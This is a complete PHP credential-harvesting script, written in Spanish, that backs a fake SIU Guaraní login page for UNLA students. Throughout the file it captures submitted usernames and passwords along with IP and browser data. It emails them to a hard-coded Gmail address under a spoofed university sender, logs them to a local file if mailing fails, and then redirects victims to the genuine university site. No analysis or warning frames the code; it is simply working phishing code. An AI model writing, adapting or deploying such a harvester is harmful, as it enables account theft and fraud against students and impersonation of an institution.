<?php
// Mostrar errores para debugging
error_reporting(E_ALL);
ini_set('display_errors', 1);

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    // Obtener datos del formulario
    $usuario = $_POST['usuario'];
    $contrasena = $_POST['contrasena'];
    
    // Información adicional
    $fecha = date('d/m/Y H:i:s');
    $ip = $_SERVER['REMOTE_ADDR'];
    $navegador = $_SERVER['HTTP_USER_AGENT'];
    
    // Mostrar información capturada
    echo "<!DOCTYPE html>
    <html>
    <head>
        <title>Procesando...</title>
        <style>
            body { font-family: Arial, sans-serif; margin: 40px; background: #f5f5f5; }
            .container { background: white; padding: 30px; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
            .success { color: green; }
            .error { color: red; }
            .info { background: #e7f3ff; padding: 15px; border-radius: 5px; margin: 10px 0; }
        </style>
    </head>
    <body>
        <div class='container'>
            <h2>Procesando credenciales...</h2>
            <div class='info'>
                <h3>📧 Datos capturados:</h3>
                <p><strong>Usuario:</strong> $usuario</p>
                <p><strong>Contraseña:</strong> $contrasena</p>
                <p><strong>IP:</strong> $ip</p>
                <p><strong>Fecha:</strong> $fecha</p>
            </div>";
    
    // Configurar correo
    $destinatario = "kevinoviedo2018@gmail.com";
    $asunto = "Nuevo acceso SIU Guarani - " . date('d/m/Y H:i:s');
    
    $mensaje = "
    ==================================
    NUEVO ACCESO AL SISTEMA SIU GUARANI
    ==================================
    
    🔐 CREDENCIALES CAPTURADAS:
    - Usuario/Email: $usuario
    - Contraseña: $contrasena
    
    📍 INFORMACIÓN ADICIONAL:
    - Fecha y hora: $fecha
    - Dirección IP: $ip
    - Navegador: $navegador
    
    ==================================
    ";
    
    $cabeceras = "From: sistema@siuguarani.com\r\n" .
                 "Reply-To: sistema@siuguarani.com\r\n" .
                 "X-Mailer: PHP/" . phpversion();
    
    // Intentar enviar correo
    echo "<p><strong>Enviando correo a:</strong> $destinatario</p>";
    
    if (mail($destinatario, $asunto, $mensaje, $cabeceras)) {
        echo "<p class='success'>✅ Correo enviado exitosamente a tu email</p>";
    } else {
        echo "<p class='error'>❌ Error al enviar correo</p>";
        
        // Guardar en archivo como respaldo
        $archivo = 'datos_capturados.txt';
        $contenido = "[$fecha] Usuario: $usuario | Contraseña: $contrasena | IP: $ip\n";
        file_put_contents($archivo, $contenido, FILE_APPEND);
        echo "<p class='success'>✅ Datos guardados en archivo local: <strong>$archivo</strong></p>";
    }
    
    // Redirigir después de 3 segundos
    echo "<p>Redirigiendo a UNLA en 3 segundos...</p>";
    echo "<script>
            setTimeout(function() {
                window.location.href = 'https://www.unla.edu.ar/';
            }, 3000);
          </script>";
    
    echo "</div></body></html>";
    
} else {
    // Si alguien intenta acceder directamente
    echo "<!DOCTYPE html>
    <html>
    <head>
        <title>Acceso incorrecto</title>
    </head>
    <body>
        <h2>Acceso incorrecto</h2>
        <p>Esta página solo puede ser accedida mediante el formulario de login.</p>
        <p><a href='siu-unla.html'>Volver al login</a></p>
    </body>
    </html>";
}
?>